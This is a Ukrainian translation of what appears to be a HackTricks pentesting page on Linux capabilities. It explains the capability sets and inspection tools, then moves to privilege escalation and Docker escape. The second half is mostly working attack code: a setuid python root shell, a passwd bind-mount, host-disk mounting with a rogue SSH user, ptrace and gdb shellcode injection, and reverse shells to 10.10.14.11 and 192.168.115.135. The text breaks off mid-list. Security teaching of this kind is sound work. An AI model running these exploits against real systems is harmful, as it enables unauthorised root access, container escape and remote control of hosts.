# <span class="translation-source-anchor" id="linux-capabilities"></span>Можливості Linux

{{#include ../../banners/hacktricks-training.md}}

Можливості Linux **поділяють привілеї root на менші окремі одиниці**, даючи змогу процесам мати лише частину привілеїв. Це зменшує ризики, оскільки повні привілеї root не надаються без потреби.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Проблема:

- Звичайні користувачі мають обмежені дозволи на такі операції, як відкриття необроблених сокетів або прив’язування до інтернет-портів із номером нижче 1024; можливості дають змогу надати дозвіл лише на потрібну операцію, а не повні привілеї root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Набори можливостей:

Linux надає ці набори можливостей для кожного потоку, а ядро застосовує відповідні обмеження, коли процес змінює облікові дані або виконує файл.<sup>[[14]](#references)</sup>

1. **Успадкований (CapInh)**:

   - **Призначення**: визначає можливості, які можуть увійти до дозволеного набору після `execve()`, якщо виконуваний файл має відповідні успадковувані файлові можливості.
   - **Функціональність**: успадковуваний набір потоку зберігається під час `execve()`; сам по собі він не активує ці можливості.
   - **Обмеження**: додавання можливості до цього набору обмежується дозволеним і граничним наборами.<sup>[[14]](#references)</sup>

2. **Ефективний (CapEff)**:

   - **Призначення**: представляє фактичні можливості, які процес використовує в певний момент.
   - **Функціональність**: це набір можливостей, який ядро перевіряє, щоб надати дозвіл на різні операції. Для файлів цей набір може бути прапорцем, що вказує, чи слід вважати дозволені для файлу можливості ефективними.
   - **Значення**: ефективний набір має вирішальне значення для негайної перевірки привілеїв і є активним набором можливостей, якими може користуватися процес.

3. **Дозволений (CapPrm)**:

   - **Призначення**: визначає максимальний набір можливостей, якими може володіти процес.
   - **Функціональність**: процес може перенести можливість із дозволеного набору до ефективного, отримавши змогу нею користуватися. Він також може вилучити можливості зі свого дозволеного набору.
   - **Межа**: якщо можливість вилучено з цього набору, зазвичай її не можна відновити без виконання файлу, який її надає, або іншого привілейованого переходу.<sup>[[14]](#references)</sup>

4. **Граничний (CapBnd)**:

   - **Призначення**: обмежує можливості, які процес може отримати з файлу під час `execve()`, а також можливості, які він може додати до свого успадковуваного набору.
   - **Функціональність**: набір успадковується через `fork()` і зберігається під час `execve()`; за наявності в викликача `CAP_SETPCAP` можливості можна вилучати з нього.
   - **Приклад використання**: вилучення непотрібних можливостей із цього набору обмежує подальше набуття привілеїв.<sup>[[14]](#references)</sup>

5. **Фоновий (CapAmb)**:
   - **Призначення**: дає змогу вибраним можливостям залишатися дозволеними й ефективними під час `execve()` непривілейованої програми.
   - **Функціональність**: якщо виконуваний файл не є привілейованим, можливості ambient додаються до нових дозволених і ефективних наборів.
   - **Обмеження**: можливість може бути ambient, лише доки вона присутня і в дозволеному, і в успадковуваному наборах; виконання файлу з set-user-ID/set-group-ID або файла з можливостями очищає набір ambient.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Можливості процесів і бінарних файлів

### <span class="translation-source-anchor" id="processes-capabilities"></span>Можливості процесів

Щоб переглянути можливості певного процесу, скористайтеся файлом **status** у каталозі /proc. Оскільки він містить більше відомостей, обмежимося лише інформацією, пов’язаною з можливостями Linux.\
Зверніть увагу: для всіх запущених процесів інформація про можливості зберігається окремо для кожного потоку, тоді як можливості файлів зберігаються в розширених атрибутах `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Визначення можливостей можна знайти у файлі /usr/include/linux/capability.h

Можливості поточного процесу можна переглянути за допомогою `cat /proc/self/status` або `capsh --print`, а можливості інших процесів — у `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

У більшості систем ця команда має повернути п’ять рядків із можливостями.<sup>[[15]](#references)</sup>

- CapInh = успадковані можливості
- CapPrm = дозволені можливості
- CapEff = ефективні можливості
- CapBnd = обмежувальний набір
- CapAmb = набір можливостей ambient

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Ці шістнадцяткові числа незрозумілі. За допомогою утиліти `capsh` можна декодувати їх у назви можливостей.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Тепер перевірмо, які **можливості** використовує `ping`:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Хоча цей спосіб працює, є й інший, простіший. Щоб переглянути можливості запущеного процесу, скористайтеся інструментом **getpcaps** , указавши після нього ідентифікатор процесу (PID); також можна передати список ідентифікаторів процесів.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Перевірмо можливості `tcpdump` після надання бінарному файлу `cap_net_admin` і `cap_net_raw` для перехоплення мережевого трафіку (`tcpdump` запущено в процесі 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Як бачите, можливості відповідають результатам, отриманим двома способами перевірки процесу. Інструмент `getpcaps` використовує libcap для отримання даних про можливості цільового процесу й виводить їх у текстовому вигляді; він приймає один або кілька PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Можливості бінарних файлів

Бінарні файли можуть мати файлові можливості, які застосовуються під час виконання. Наприклад, бінарний файл `ping` може мати можливість `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

За допомогою `getcap -r` можна **знайти бінарні файли з можливостями** .<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Скидання можливостей за допомогою capsh

Якщо вилучити `CAP_NET_RAW` з поточного обмежувального набору, програма, якій потрібна ця можливість, більше не зможе її використовувати.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Окрім виводу самої команди _capsh_ , помилку має також видати сама команда _tcpdump_ .

> /bin/bash: /usr/sbin/tcpdump: Операцію не дозволено

Помилка свідчить, що `tcpdump` не може виконати запитану файлову можливість після вилучення `CAP_NET_RAW` з обмежувального набору.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Вилучення можливостей

Вилучити можливості файлу можна за допомогою `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Можливості користувача

Linux не призначає файлові можливості безпосередньо користувачеві, який входить у систему, але модуль PAM `pam_cap` може задавати успадковувані можливості для автентифікованих сеансів за допомогою `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Кожен запис зіставляє розділені комами назви або номери можливостей з одним або кількома іменами користувачів.<sup>[[17]](#references)</sup>
Приклад файлу:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Можливості середовища

Компіляція наведеної нижче програми дає змогу **запустити оболонку bash у середовищі, що надає можливості**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

У **оболонці bash, запущеній скомпільованим бінарним файлом з ambient-можливостями**, можна побачити **нові можливості** (звичайний користувач не матиме жодної можливості в розділі «поточні»).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Можна **додавати лише можливості, наявні** одночасно в наборах дозволених і успадковуваних можливостей.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Бінарні файли з підтримкою можливостей і без неї

Бінарний файл без підтримки можливостей — це програма з файловими можливостями, яка не використовує libcap для керування ними. Якщо встановлено ефективний біт файлу, ядро вмикає дозволені можливості файлу в ефективному наборі процесу; виконання може завершитися помилкою, якщо процес не отримав усіх дозволених можливостей.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Можливості служб

Системна служба, що працює від імені root, може зберігати широкі можливості, якщо середовище її виконання їх не обмежує. У модулі systemd параметр `User=` задає користувача служби, а `AmbientCapabilities=` додає вказані можливості до ambient-набору процесу, який запускається.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Можливості в контейнерах Docker

Docker запускає контейнери з типовим набором можливостей, який можна змінити за допомогою `--cap-add` і `--cap-drop`; контейнер можна перевірити за допомогою `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Підвищення привілеїв / вихід із контейнера

Можливості корисні, коли ви **хочете обмежити власні процеси після виконання привілейованих операцій** (наприклад, після налаштування chroot і прив’язування до сокета). Однак їх можна використати зловмисно, передавши їм шкідливі команди або аргументи, які потім виконуються від імені root.<sup>[[2]](#references)</sup>

За допомогою `setcap` можна примусово призначити програмам файлові можливості, а за допомогою `getcap` — переглянути їх.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Для текстового запису можливостей файла `+ep` додає вказану можливість до ефективного та дозволеного наборів; `-` знімає вибрані прапорці.<sup>[[21]](#references)</sup>

Щоб знайти програми з можливостями в системі або каталозі, скористайтеся `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Приклад експлуатації

У наведеному нижче прикладі бінарний файл `/usr/bin/python2.6` виявився вразливим до підвищення привілеїв:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

**Можливості** , потрібні `tcpdump`, щоб **дозволити будь-якому користувачеві перехоплювати пакети**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Особливий випадок, коли назву можливості не вказано

У текстовому форматі libcap, якщо команда `getcap myelf` виводить `myelf =ep`, це означає, що **усі можливості** позначено як ефективні та дозволені, з урахуванням обмежувального набору процесу, простору імен користувача й інших обмежень виконання. Порожній набір файлових можливостей записується як `myelf =` (без `e` чи `p`); він відрізняється від файла без атрибута можливостей. Файл із можливістю `=ep` сам по собі не змінює UID процесу на root, але програма, що може використовувати `CAP_DAC_READ_SEARCH` або `CAP_DAC_OVERRIDE`, може читати файли, які інакше були б недоступні для читання через її Unix UID. Перш ніж вважати параметри введення шляхом привілейованого читання файлів, перевірте режим доступу до фактичного виконуваного файла, простір імен та ефективні можливості. Див. [текстовий формат можливостей](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) і [поведінку порожнього значення](https://man7.org/linux/man-pages/man8/getcap.8.html) в libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** — надзвичайно потужна можливість Linux, яку часто прирівнюють майже до рівня root через широкі **адміністративні привілеї**, зокрема монтування пристроїв і керування функціями ядра. Хоча `CAP_SYS_ADMIN` незамінна для контейнерів, що імітують цілі системи, **вона створює значні проблеми безпеки**, особливо в контейнеризованих середовищах, через потенційне підвищення привілеїв і компрометацію системи. Тому її використання потребує ретельної оцінки безпеки та обережного керування, при цьому бажано відмовлятися від цієї можливості в контейнерах для конкретних застосунків, дотримуючись **принципу найменших привілеїв** і зменшуючи поверхню атаки.<sup>[[14]](#references)</sup>

Під час переходу між просторами імен важливо враховувати область дії: `setns()` перевіряє `CAP_SYS_ADMIN` щодо простору імен користувача, якому належить цільовий простір. Для входу в простір імен монтування також потрібна `CAP_SYS_CHROOT` у просторі імен користувача викликувача. Отже, можливість, наявна лише всередині приватного перемапленого простору імен користувача, не дає довільно входити в початкові простори імен хоста.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

За допомогою Python можна змонтувати змінений файл _passwd_ поверх справжнього файла _passwd_ :

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

І нарешті, **змонтуйте** змінений файл `passwd` у `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Після цього ви зможете **увійти як root за допомогою `su`** , використавши пароль «password».

**Приклад із середовищем (вихід із Docker-контейнера)**

Перевірити ввімкнені можливості всередині контейнера Docker можна за допомогою:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

У попередньому виводі видно, що можливість SYS_ADMIN увімкнена.<sup>[[14]](#references)</sup>

- **Монтування**

За наявності відповідного доступу до пристроїв і просторів імен це може дати змогу контейнеру Docker **змонтувати диск хоста й отримати доступ до його вмісту**. Вузол пристрою має представляти реальний пристрій хоста, група пристроїв має дозволяти доступ до нього, а для монтування файлової системи на основі блокового пристрою потрібна можливість `CAP_SYS_ADMIN` у початковому просторі імен користувачів.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Повний доступ**

За допомогою попереднього методу нам вдалося отримати доступ до диска хоста.\
Якщо на хості запущено сервер **ssh** , можна **створити користувача на змонтованому диску** й отримати доступ через SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Читання та запис безпосередньо в `/mnt/host` уже означають доступ до файлової системи хоста. Остаточний `chroot` лише спрощує роботу з шляхами й додатково потребує `CAP_SYS_CHROOT`; саме цей крок не забезпечує вихід із контейнера.

## CAP_SYS_PTRACE

З `CAP_SYS_PTRACE` процес може трасувати й перевіряти інші процеси, видимі в його просторі імен PID. Щоб звертатися до процесів хоста з контейнера Docker, спільно використовуйте простір імен PID хоста за допомогою `--pid=host` (або приєднайтеся до простору імен, що містить цільовий процес).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** надає можливість використовувати функції налагодження та трасування системних викликів, передбачені `ptrace(2)`, а також виклики приєднання до пам’яті іншого процесу, як-от `process_vm_readv(2)` і `process_vm_writev(2)`. Попри користь для діагностики й моніторингу, якщо `CAP_SYS_PTRACE` увімкнено без обмежувальних заходів, як-от фільтра seccomp для `ptrace(2)`, це може суттєво послабити безпеку системи. Зокрема, цю можливість можна використати для обходу інших обмежень безпеки, особливо встановлених seccomp, як показано в [прикладах експлойтів (PoC), як-от цей](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Приклад із бінарним файлом (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Приклад із бінарним файлом (gdb)**

`gdb` з можливістю `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Наявність можливості в налагоджувача — це лише зачіпка для перевірки. З’ясуйте, чи може поточний процес виконати саме цей файл (з урахуванням дозволів групи й ACL), чи буде `CAP_SYS_PTRACE` ефективною після запуску, а також чи видима ціль із вищими привілеями та чи можна приєднатися до неї в тому самому просторі імен PID. На результат можуть вплинути `no_new_privs`, монтування з параметром `nosuid`, обмежувальна множина можливостей, Yama, seccomp або LSM. Див. [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) і [документацію ядра щодо Yama](https://docs.kernel.org/admin-guide/LSM/Yama.html). Перелічіть метадані файлів і процесів, не приєднуючись до цільового процесу.

Створіть за допомогою msfvenom шелл-код для впровадження в пам’ять через gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Налагодьте процес root за допомогою gdb і скопіюйте та вставте попередньо згенеровані рядки gdb:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Приклад із середовищем (вихід із Docker) — ще одне зловживання gdb**

Якщо встановлено **GDB** (або ви можете встановити його, наприклад, за допомогою `apk add gdb` чи `apt install gdb`), можна **налагоджувати видимий процес хоста** і змусити його викликати функцію `system`. Для цього потрібна ефективна `CAP_SYS_PTRACE` у просторі імен користувачів цільового процесу та видимість PID хоста; **не** потрібна `CAP_SYS_ADMIN`. Yama, стан, що забороняє створення дампа, seccomp і політика LSM усе ще можуть блокувати приєднання.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Ви не зможете побачити результат виконання команди, але цей процес виконає її (тож отримайте зворотну оболонку).

> [!WARNING]
> Якщо ви отримали помилку «У поточному контексті немає символу "system"», перевірте попередній приклад завантаження шелл-коду в програму за допомогою gdb.

**Приклад із середовищем (вихід із Docker-контейнера) — ін’єкція шелл-коду**

Перевірити дозволені можливості всередині контейнера Docker можна за допомогою:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Перелік **процесів** , запущених на **хості** `ps -eaf`

1. Визначити **архітектуру** `uname -m`
